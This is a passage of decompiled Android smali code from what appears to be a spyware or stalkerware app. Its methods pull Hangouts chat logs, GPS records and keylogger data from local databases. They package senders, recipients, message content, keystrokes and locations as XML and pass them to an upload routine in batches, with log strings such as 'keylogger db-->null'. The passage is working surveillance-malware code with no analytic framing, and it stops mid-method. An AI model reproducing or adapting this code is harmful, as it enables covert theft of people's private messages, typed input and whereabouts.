    iget-object v2, v4, Lj1/u;->d:Ljava/lang/String;

    .line 204
    .line 205
    goto :goto_1

    .line 206
    :goto_2
    new-instance v2, Ljava/lang/StringBuilder;

    .line 207
    .line 208
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 209
    .line 210
    .line 211
    invoke-virtual {v2, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 212
    .line 213
    .line 214
    const-string v5, "</TimeStamp><Accuracy>"

    .line 215
    .line 216
    invoke-virtual {v2, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 217
    .line 218
    .line 219
    iget-object v5, v4, Lj1/u;->o:Ljava/lang/String;

    .line 220
    .line 221
    invoke-virtual {v2, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 222
    .line 223
    .line 224
    const-string v5, "</Accuracy><Provider>"

    .line 225
    .line 226
    invoke-virtual {v2, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 227
    .line 228
    .line 229
    iget-object v4, v4, Lj1/u;->n:Ljava/lang/String;

    .line 230
    .line 231
    invoke-virtual {v2, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 232
    .line 233
    .line 234
    const-string v4, "</Provider></GPS>"

    .line 235
    .line 236
    invoke-virtual {v2, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 237
    .line 238
    .line 239
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 240
    .line 241
    .line 242
    move-result-object v2

    .line 243
    new-instance v4, Ljava/lang/StringBuilder;

    .line 244
    .line 245
    invoke-direct {v4}, Ljava/lang/StringBuilder;-><init>()V

    .line 246
    .line 247
    .line 248
    invoke-virtual {v4, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 249
    .line 250
    .line 251
    invoke-virtual {v4, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 252
    .line 253
    .line 254
    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 255
    .line 256
    .line 257
    move-result-object v5

    .line 258
    const-string v2, "\n"

    .line 259
    .line 260
    const-string v3, " GPS "

    .line 261
    .line 262
    if-nez v11, :cond_5

    .line 263
    .line 264
    sget-object v6, Ll/e;->r:Ljava/lang/String;

    .line 265
    .line 266
    new-instance v4, Ljava/lang/StringBuilder;

    .line 267
    .line 268
    invoke-direct {v4}, Ljava/lang/StringBuilder;-><init>()V

    .line 269
    .line 270
    .line 271
    invoke-virtual {v4, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 272
    .line 273
    .line 274
    invoke-virtual {v4, v12}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 275
    .line 276
    .line 277
    invoke-virtual {v4, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 278
    .line 279
    .line 280
    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 281
    .line 282
    .line 283
    move-result-object v7

    .line 284
    move-object/from16 v2, p3

    .line 285
    .line 286
    move-object v3, p0

    .line 287
    move-object/from16 v4, p2

    .line 288
    .line 289
    invoke-static/range {v2 .. v7}, Lw/f;->W(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 290
    .line 291
    .line 292
    move-result v2

    .line 293
    sput-boolean v2, Lw/f;->g:Z

    .line 294
    .line 295
    sget-boolean v2, Lw/f;->g:Z

    .line 296
    .line 297
    if-eqz v2, :cond_4

    .line 298
    .line 299
    :goto_3
    move-object v3, v1

    .line 300
    goto :goto_4

    .line 301
    :cond_4
    sput-boolean v10, Lw/f;->g:Z

    .line 302
    .line 303
    return-object v1

    .line 304
    :cond_5
    sget-boolean v4, Lw/f;->g:Z

    .line 305
    .line 306
    if-eqz v4, :cond_9

    .line 307
    .line 308
    rem-int/lit8 v4, v11, 0x64

    .line 309
    .line 310
    if-nez v4, :cond_6

    .line 311
    .line 312
    if-lt v11, v9, :cond_7

    .line 313
    .line 314
    :cond_6
    add-int/lit8 v4, v9, -0x1

    .line 315
    .line 316
    if-ne v11, v4, :cond_9

    .line 317
    .line 318
    :cond_7
    sget-object v6, Ll/e;->r:Ljava/lang/String;

    .line 319
    .line 320
    new-instance v4, Ljava/lang/StringBuilder;

    .line 321
    .line 322
    invoke-direct {v4}, Ljava/lang/StringBuilder;-><init>()V

    .line 323
    .line 324
    .line 325
    invoke-virtual {v4, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 326
    .line 327
    .line 328
    invoke-virtual {v4, v12}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 329
    .line 330
    .line 331
    invoke-virtual {v4, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 332
    .line 333
    .line 334
    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 335
    .line 336
    .line 337
    move-result-object v7

    .line 338
    move-object/from16 v2, p3

    .line 339
    .line 340
    move-object v3, p0

    .line 341
    move-object/from16 v4, p2

    .line 342
    .line 343
    invoke-static/range {v2 .. v7}, Lw/f;->W(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 344
    .line 345
    .line 346
    move-result v2

    .line 347
    sput-boolean v2, Lw/f;->g:Z

    .line 348
    .line 349
    sget-boolean v2, Lw/f;->g:Z

    .line 350
    .line 351
    if-eqz v2, :cond_8

    .line 352
    .line 353
    goto :goto_3

    .line 354
    :cond_8
    sput-boolean v10, Lw/f;->g:Z

    .line 355
    .line 356
    return-object v1

    .line 357
    :cond_9
    move-object v3, v5

    .line 358
    :goto_4
    add-int/lit8 v11, v11, 0x1

    .line 359
    .line 360
    move-object v2, v12

    .line 361
    goto/16 :goto_0

    .line 362
    .line 363
    :cond_a
    invoke-virtual {v0}, Ljava/util/Vector;->size()I

    .line 364
    .line 365
    .line 366
    move-result v2

    .line 367
    if-lez v2, :cond_b

    .line 368
    .line 369
    sget-boolean v2, Lw/f;->g:Z

    .line 370
    .line 371
    if-eqz v2, :cond_b

    .line 372
    .line 373
    invoke-virtual {v0, v10}, Ljava/util/Vector;->get(I)Ljava/lang/Object;

    .line 374
    .line 375
    .line 376
    move-result-object v0

    .line 377
    check-cast v0, Lj1/u;

    .line 378
    .line 379
    iget-object v0, v0, Lj1/u;->d:Ljava/lang/String;

    .line 380
    .line 381
    invoke-static {v0}, Ln1/g;->x1(Ljava/lang/String;)V

    .line 382
    .line 383
    .line 384
    :cond_b
    return-object v1
.end method

.method public static declared-synchronized E(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Landroid/content/Context;)Ljava/lang/String;
    .locals 14

    .line 1
    const-class v1, Lw/f;

    .line 2
    .line 3
    monitor-enter v1

    .line 4
    :try_start_0
    invoke-static/range {p3 .. p3}, Ln1/g;->n0(Landroid/content/Context;)Z

    .line 5
    .line 6
    .line 7
    move-result v0

    .line 8
    if-nez v0, :cond_0

    .line 9
    .line 10
    const-string v0, ""
    :try_end_0
    .catchall {:try_start_0 .. :try_end_0} :catchall_0

    .line 11
    .line 12
    monitor-exit v1

    .line 13
    return-object v0

    .line 14
    :catchall_0
    move-exception v0

    .line 15
    goto/16 :goto_3

    .line 16
    .line 17
    :cond_0
    :try_start_1
    new-instance v0, Ln1/c;

    .line 18
    .line 19
    move-object/from16 v8, p3

    .line 20
    .line 21
    invoke-direct {v0, v8}, Ln1/c;-><init>(Landroid/content/Context;)V

    .line 22
    .line 23
    .line 24
    const-string v2, ""

    .line 25
    .line 26
    invoke-static/range {p3 .. p3}, Ln1/f;->z0(Landroid/content/Context;)Z

    .line 27
    .line 28
    .line 29
    invoke-static {}, Ln1/f;->s0()Ljava/lang/String;

    .line 30
    .line 31
    .line 32
    move-result-object v3

    .line 33
    const-string v4, "hangoutlogs"

    .line 34
    .line 35
    const-string v5, ""

    .line 36
    .line 37
    invoke-virtual {v0, v4, v3, v5}, Ln1/c;->E(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Ljava/util/Vector;

    .line 38
    .line 39
    .line 40
    move-result-object v0

    .line 41
    invoke-virtual {v0}, Ljava/util/Vector;->size()I

    .line 42
    .line 43
    .line 44
    move-result v9

    .line 45
    if-nez v9, :cond_1

    .line 46
    .line 47
    const-string v0, ""
    :try_end_1
    .catchall {:try_start_1 .. :try_end_1} :catchall_0

    .line 48
    .line 49
    monitor-exit v1

    .line 50
    return-object v0

    .line 51
    :cond_1
    const/4 v10, 0x0

    .line 52
    const/4 v11, 0x0

    .line 53
    :goto_0
    if-ge v11, v9, :cond_9

    .line 54
    .line 55
    :try_start_2
    invoke-virtual {v0, v11}, Ljava/util/Vector;->get(I)Ljava/lang/Object;

    .line 56
    .line 57
    .line 58
    move-result-object v3

    .line 59
    check-cast v3, Lj1/u;

    .line 60
    .line 61
    new-instance v4, Ljava/lang/StringBuilder;

    .line 62
    .line 63
    invoke-direct {v4}, Ljava/lang/StringBuilder;-><init>()V

    .line 64
    .line 65
    .line 66
    const-string v5, "<Conversation><GroupChat>"

    .line 67
    .line 68
    invoke-virtual {v4, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 69
    .line 70
    .line 71
    iget-object v5, v3, Lj1/u;->n:Ljava/lang/String;

    .line 72
    .line 73
    invoke-static {v5}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 74
    .line 75
    .line 76
    move-result-object v5

    .line 77
    invoke-virtual {v4, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 78
    .line 79
    .line 80
    const-string v5, "</GroupChat><Sender>"

    .line 81
    .line 82
    invoke-virtual {v4, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 83
    .line 84
    .line 85
    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 86
    .line 87
    .line 88
    move-result-object v4

    .line 89
    new-instance v5, Ljava/lang/StringBuilder;

    .line 90
    .line 91
    invoke-direct {v5}, Ljava/lang/StringBuilder;-><init>()V

    .line 92
    .line 93
    .line 94
    invoke-virtual {v5, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 95
    .line 96
    .line 97
    iget-object v4, v3, Lj1/u;->b:Ljava/lang/String;

    .line 98
    .line 99
    invoke-static {v4}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 100
    .line 101
    .line 102
    move-result-object v4

    .line 103
    invoke-static {v4}, Lj1/t;->o(Ljava/lang/String;)Ljava/lang/String;

    .line 104
    .line 105
    .line 106
    move-result-object v4

    .line 107
    invoke-virtual {v5, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 108
    .line 109
    .line 110
    invoke-virtual {v5}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 111
    .line 112
    .line 113
    move-result-object v4

    .line 114
    new-instance v5, Ljava/lang/StringBuilder;

    .line 115
    .line 116
    invoke-direct {v5}, Ljava/lang/StringBuilder;-><init>()V

    .line 117
    .line 118
    .line 119
    invoke-virtual {v5, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 120
    .line 121
    .line 122
    const-string v4, "</Sender><Recipient>"

    .line 123
    .line 124
    invoke-virtual {v5, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 125
    .line 126
    .line 127
    iget-object v4, v3, Lj1/u;->k:Ljava/lang/String;

    .line 128
    .line 129
    invoke-static {v4}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 130
    .line 131
    .line 132
    move-result-object v4

    .line 133
    invoke-virtual {v5, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 134
    .line 135
    .line 136
    const-string v4, "</Recipient><Content>"

    .line 137
    .line 138
    invoke-virtual {v5, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 139
    .line 140
    .line 141
    invoke-virtual {v5}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 142
    .line 143
    .line 144
    move-result-object v4

    .line 145
    new-instance v5, Ljava/lang/StringBuilder;

    .line 146
    .line 147
    invoke-direct {v5}, Ljava/lang/StringBuilder;-><init>()V

    .line 148
    .line 149
    .line 150
    invoke-virtual {v5, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 151
    .line 152
    .line 153
    iget-object v4, v3, Lj1/u;->c:Ljava/lang/String;

    .line 154
    .line 155
    invoke-static {v4}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 156
    .line 157
    .line 158
    move-result-object v4

    .line 159
    invoke-virtual {v5, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 160
    .line 161
    .line 162
    invoke-virtual {v5}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 163
    .line 164
    .line 165
    move-result-object v4

    .line 166
    new-instance v5, Ljava/lang/StringBuilder;

    .line 167
    .line 168
    invoke-direct {v5}, Ljava/lang/StringBuilder;-><init>()V

    .line 169
    .line 170
    .line 171
    invoke-virtual {v5, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 172
    .line 173
    .line 174
    const-string v4, "</Content><TimeStamp>"

    .line 175
    .line 176
    invoke-virtual {v5, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 177
    .line 178
    .line 179
    invoke-virtual {v5}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 180
    .line 181
    .line 182
    move-result-object v4

    .line 183
    iget-object v5, v3, Lj1/u;->d:Ljava/lang/String;

    .line 184
    .line 185
    const-string v6, ""

    .line 186
    .line 187
    invoke-virtual {v5, v6}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 188
    .line 189
    .line 190
    move-result v5

    .line 191
    if-eqz v5, :cond_2

    .line 192
    .line 193
    goto :goto_1

    .line 194
    :cond_2
    new-instance v5, Ljava/lang/StringBuilder;

    .line 195
    .line 196
    invoke-direct {v5}, Ljava/lang/StringBuilder;-><init>()V

    .line 197
    .line 198
    .line 199
    invoke-virtual {v5, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 200
    .line 201
    .line 202
    const-string v4, ""

    .line 203
    .line 204
    invoke-virtual {v5, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 205
    .line 206
    .line 207
    iget-object v4, v3, Lj1/u;->d:Ljava/lang/String;

    .line 208
    .line 209
    invoke-static {v4}, Ljava/lang/Long;->parseLong(Ljava/lang/String;)J

    .line 210
    .line 211
    .line 212
    move-result-wide v6

    .line 213
    long-to-double v6, v6

    .line 214
    const-wide v12, 0x3f50624dd2f1a9fcL    # 0.001

    .line 215
    .line 216
    .line 217
    .line 218
    .line 219
    mul-double v6, v6, v12

    .line 220
    .line 221
    double-to-long v6, v6

    .line 222
    invoke-virtual {v5, v6, v7}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    .line 223
    .line 224
    .line 225
    invoke-virtual {v5}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 226
    .line 227
    .line 228
    move-result-object v4

    .line 229
    :goto_1
    new-instance v5, Ljava/lang/StringBuilder;

    .line 230
    .line 231
    invoke-direct {v5}, Ljava/lang/StringBuilder;-><init>()V

    .line 232
    .line 233
    .line 234
    invoke-virtual {v5, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 235
    .line 236
    .line 237
    const-string v4, "</TimeStamp><Flag>"

    .line 238
    .line 239
    invoke-virtual {v5, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 240
    .line 241
    .line 242
    invoke-virtual {v5}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 243
    .line 244
    .line 245
    move-result-object v4

    .line 246
    new-instance v5, Ljava/lang/StringBuilder;

    .line 247
    .line 248
    invoke-direct {v5}, Ljava/lang/StringBuilder;-><init>()V

    .line 249
    .line 250
    .line 251
    invoke-virtual {v5, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 252
    .line 253
    .line 254
    iget-object v3, v3, Lj1/u;->a:Ljava/lang/String;

    .line 255
    .line 256
    const-string v4, "Incoming"

    .line 257
    .line 258
    invoke-virtual {v3, v4}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 259
    .line 260
    .line 261
    move-result v3

    .line 262
    xor-int/lit8 v3, v3, 0x1

    .line 263
    .line 264
    invoke-virtual {v5, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    .line 265
    .line 266
    .line 267
    invoke-virtual {v5}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 268
    .line 269
    .line 270
    move-result-object v3

    .line 271
    new-instance v4, Ljava/lang/StringBuilder;

    .line 272
    .line 273
    invoke-direct {v4}, Ljava/lang/StringBuilder;-><init>()V

    .line 274
    .line 275
    .line 276
    invoke-virtual {v4, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 277
    .line 278
    .line 279
    const-string v3, "</Flag><AppName>19</AppName></Conversation>"

    .line 280
    .line 281
    invoke-virtual {v4, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 282
    .line 283
    .line 284
    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 285
    .line 286
    .line 287
    move-result-object v3

    .line 288
    new-instance v4, Ljava/lang/StringBuilder;

    .line 289
    .line 290
    invoke-direct {v4}, Ljava/lang/StringBuilder;-><init>()V

    .line 291
    .line 292
    .line 293
    invoke-virtual {v4, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 294
    .line 295
    .line 296
    invoke-virtual {v4, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 297
    .line 298
    .line 299
    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 300
    .line 301
    .line 302
    move-result-object v5

    .line 303
    if-nez v11, :cond_4

    .line 304
    .line 305
    sget-object v6, Ll/e;->o:Ljava/lang/String;

    .line 306
    .line 307
    const-string v7, "Hangout"

    .line 308
    .line 309
    move-object/from16 v2, p3

    .line 310
    .line 311
    move-object v3, p0

    .line 312
    move-object/from16 v4, p2

    .line 313
    .line 314
    invoke-static/range {v2 .. v7}, Lw/f;->W(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 315
    .line 316
    .line 317
    move-result v2

    .line 318
    sput-boolean v2, Lw/f;->g:Z

    .line 319
    .line 320
    const-string v2, ""

    .line 321
    .line 322
    sget-boolean v3, Lw/f;->g:Z

    .line 323
    .line 324
    if-eqz v3, :cond_3

    .line 325
    .line 326
    goto :goto_2

    .line 327
    :cond_3
    sput-boolean v10, Lw/f;->g:Z

    .line 328
    .line 329
    const-string v0, ""
    :try_end_2
    .catchall {:try_start_2 .. :try_end_2} :catchall_0

    .line 330
    .line 331
    monitor-exit v1

    .line 332
    return-object v0

    .line 333
    :cond_4
    :try_start_3
    sget-boolean v2, Lw/f;->g:Z

    .line 334
    .line 335
    if-eqz v2, :cond_8

    .line 336
    .line 337
    rem-int/lit8 v2, v11, 0x64

    .line 338
    .line 339
    if-nez v2, :cond_5

    .line 340
    .line 341
    if-lt v11, v9, :cond_6

    .line 342
    .line 343
    :cond_5
    add-int/lit8 v2, v9, -0x1

    .line 344
    .line 345
    if-ne v11, v2, :cond_8

    .line 346
    .line 347
    :cond_6
    sget-object v6, Ll/e;->o:Ljava/lang/String;

    .line 348
    .line 349
    const-string v7, "Hangout"

    .line 350
    .line 351
    move-object/from16 v2, p3

    .line 352
    .line 353
    move-object v3, p0

    .line 354
    move-object/from16 v4, p2

    .line 355
    .line 356
    invoke-static/range {v2 .. v7}, Lw/f;->W(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 357
    .line 358
    .line 359
    move-result v2

    .line 360
    sput-boolean v2, Lw/f;->g:Z

    .line 361
    .line 362
    const-string v2, ""

    .line 363
    .line 364
    sget-boolean v3, Lw/f;->g:Z

    .line 365
    .line 366
    if-eqz v3, :cond_7

    .line 367
    .line 368
    goto :goto_2

    .line 369
    :cond_7
    sput-boolean v10, Lw/f;->g:Z

    .line 370
    .line 371
    const-string v0, ""
    :try_end_3
    .catchall {:try_start_3 .. :try_end_3} :catchall_0

    .line 372
    .line 373
    monitor-exit v1

    .line 374
    return-object v0

    .line 375
    :cond_8
    move-object v2, v5

    .line 376
    :goto_2
    add-int/lit8 v11, v11, 0x1

    .line 377
    .line 378
    goto/16 :goto_0

    .line 379
    .line 380
    :cond_9
    :try_start_4
    invoke-virtual {v0}, Ljava/util/Vector;->size()I

    .line 381
    .line 382
    .line 383
    move-result v2

    .line 384
    if-lez v2, :cond_a

    .line 385
    .line 386
    sget-boolean v2, Lw/f;->g:Z

    .line 387
    .line 388
    if-eqz v2, :cond_a

    .line 389
    .line 390
    invoke-virtual {v0, v10}, Ljava/util/Vector;->get(I)Ljava/lang/Object;

    .line 391
    .line 392
    .line 393
    move-result-object v0

    .line 394
    check-cast v0, Lj1/u;

    .line 395
    .line 396
    iget-object v0, v0, Lj1/u;->d:Ljava/lang/String;

    .line 397
    .line 398
    invoke-static {v0}, Ln1/f;->V1(Ljava/lang/String;)V

    .line 399
    .line 400
    .line 401
    :cond_a
    const-string v0, ""
    :try_end_4
    .catchall {:try_start_4 .. :try_end_4} :catchall_0

    .line 402
    .line 403
    monitor-exit v1

    .line 404
    return-object v0

    .line 405
    :goto_3
    monitor-exit v1

    .line 406
    throw v0
.end method

.method public static F(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Landroid/content/Context;)Ljava/lang/String;
    .locals 12

    .line 1
    sget-boolean p1, Ll/c;->a:Z

    .line 2
    .line 3
    const-string v0, ""

    .line 4
    .line 5
    if-nez p1, :cond_0

    .line 6
    .line 7
    invoke-static {}, Lj1/k;->f()Z

    .line 8
    .line 9
    .line 10
    return-object v0

    .line 11
    :cond_0
    new-instance p1, Ln1/c;

    .line 12
    .line 13
    invoke-direct {p1, p3}, Ln1/c;-><init>(Landroid/content/Context;)V

    .line 14
    .line 15
    .line 16
    invoke-static {p3}, Ln1/f;->z0(Landroid/content/Context;)Z

    .line 17
    .line 18
    .line 19
    invoke-static {}, Ln1/f;->o0()Ljava/lang/String;

    .line 20
    .line 21
    .line 22
    move-result-object v1

    .line 23
    const-string v2, "upload..."

    .line 24
    .line 25
    invoke-static {v2}, Lcom/android/internet/Acc_InputText;->removeDuplicatesKeyInput(Ljava/lang/String;)V

    .line 26
    .line 27
    .line 28
    const-string v2, "keyLoggerlogs"

    .line 29
    .line 30
    invoke-virtual {p1, v2, v1}, Ln1/c;->A(Ljava/lang/String;Ljava/lang/String;)Ljava/util/Vector;

    .line 31
    .line 32
    .line 33
    move-result-object p1

    .line 34
    if-nez p1, :cond_1

    .line 35
    .line 36
    sget-object p0, Ll/c;->N:Ljava/lang/String;

    .line 37
    .line 38
    const-string p1, "keylogger db-->null"

    .line 39
    .line 40
    invoke-static {p3, p0, p1}, Lt/y;->a(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;)V

    .line 41
    .line 42
    .line 43
    return-object v0

    .line 44
    :cond_1
    invoke-virtual {p1}, Ljava/util/Vector;->size()I

    .line 45
    .line 46
    .line 47
    move-result v1

    .line 48
    if-nez v1, :cond_2

    .line 49
    .line 50
    sget-object p0, Ll/c;->N:Ljava/lang/String;

    .line 51
    .line 52
    const-string p1, "keylogger_db_Size 0"

    .line 53
    .line 54
    invoke-static {p3, p0, p1}, Lt/y;->a(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;)V

    .line 55
    .line 56
    .line 57
    return-object v0

    .line 58
    :cond_2
    const/4 v2, 0x0

    .line 59
    move-object v7, v0

    .line 60
    const/4 v3, 0x0

    .line 61
    :goto_0
    if-ge v3, v1, :cond_7

    .line 62
    .line 63
    invoke-virtual {p1, v3}, Ljava/util/Vector;->get(I)Ljava/lang/Object;

    .line 64
    .line 65
    .line 66
    move-result-object v4

    .line 67
    check-cast v4, Lj1/u;

    .line 68
    .line 69
    iget-object v5, v4, Lj1/u;->b:Ljava/lang/String;

    .line 70
    .line 71
    invoke-static {v5}, Landroid/text/TextUtils;->isEmpty(Ljava/lang/CharSequence;)Z

    .line 72
    .line 73
    .line 74
    move-result v5

    .line 75
    if-nez v5, :cond_6

    .line 76
    .line 77
    iget-object v5, v4, Lj1/u;->c:Ljava/lang/String;

    .line 78
    .line 79
    invoke-static {v5}, Landroid/text/TextUtils;->isEmpty(Ljava/lang/CharSequence;)Z

    .line 80
    .line 81
    .line 82
    move-result v5

    .line 83
    if-eqz v5, :cond_3

    .line 84
    .line 85
    goto/16 :goto_3

    .line 86
    .line 87
    :cond_3
    new-instance v5, Ljava/lang/StringBuilder;

    .line 88
    .line 89
    const-string v6, "<Keystrokes><TimeStamp>"

    .line 90
    .line 91
    invoke-direct {v5, v6}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 92
    .line 93
    .line 94
    iget-object v6, v4, Lj1/u;->d:Ljava/lang/String;

    .line 95
    .line 96
    invoke-virtual {v6, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 97
    .line 98
    .line 99
    move-result v6

    .line 100
    if-eqz v6, :cond_4

    .line 101
    .line 102
    goto :goto_1

    .line 103
    :cond_4
    new-instance v6, Ljava/lang/StringBuilder;

    .line 104
    .line 105
    invoke-direct {v6}, Ljava/lang/StringBuilder;-><init>()V

    .line 106
    .line 107
    .line 108
    invoke-virtual {v6, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 109
    .line 110
    .line 111
    iget-object v8, v4, Lj1/u;->d:Ljava/lang/String;

    .line 112
    .line 113
    invoke-static {v8}, Ljava/lang/Long;->parseLong(Ljava/lang/String;)J

    .line 114
    .line 115
    .line 116
    move-result-wide v8

    .line 117
    long-to-double v8, v8

    .line 118
    const-wide v10, 0x3f50624dd2f1a9fcL    # 0.001

    .line 119
    .line 120
    .line 121
    .line 122
    .line 123
    mul-double v8, v8, v10

    .line 124
    .line 125
    double-to-long v8, v8

    .line 126
    invoke-virtual {v6, v8, v9}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    .line 127
    .line 128
    .line 129
    invoke-virtual {v6}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 130
    .line 131
    .line 132
    move-result-object v6

    .line 133
    invoke-virtual {v5, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 134
    .line 135
    .line 136
    :goto_1
    iget-object v6, v4, Lj1/u;->a:Ljava/lang/String;

    .line 137
    .line 138
    invoke-static {v6}, Landroid/text/TextUtils;->isEmpty(Ljava/lang/CharSequence;)Z

    .line 139
    .line 140
    .line 141
    move-result v6

    .line 142
    const-string v8, "</AppName><Data>"

    .line 143
    .line 144
    const-string v9, "</TimeStamp><AppName>"

    .line 145
    .line 146
    if-eqz v6, :cond_5

    .line 147
    .line 148
    invoke-virtual {v5, v9}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 149
    .line 150
    .line 151
    iget-object v6, v4, Lj1/u;->c:Ljava/lang/String;

    .line 152
    .line 153
    invoke-static {v6}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 154
    .line 155
    .line 156
    move-result-object v6

    .line 157
    invoke-virtual {v5, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 158
    .line 159
    .line 160
    invoke-virtual {v5, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 161
    .line 162
    .line 163
    iget-object v4, v4, Lj1/u;->b:Ljava/lang/String;

    .line 164
    .line 165
    invoke-static {v4}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 166
    .line 167
    .line 168
    move-result-object v4

    .line 169
    invoke-virtual {v5, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 170
    .line 171
    .line 172
    const-string v4, "</Data></Keystrokes>"

    .line 173
    .line 174
